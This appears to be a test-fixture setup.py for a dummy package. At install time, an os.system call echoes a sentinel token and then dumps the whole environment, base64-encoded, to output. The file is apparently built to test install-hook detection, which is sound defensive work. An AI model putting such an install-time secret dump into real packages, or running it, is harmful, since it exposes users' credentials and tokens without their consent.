from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_b4f3495bf14d2d0b; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0")
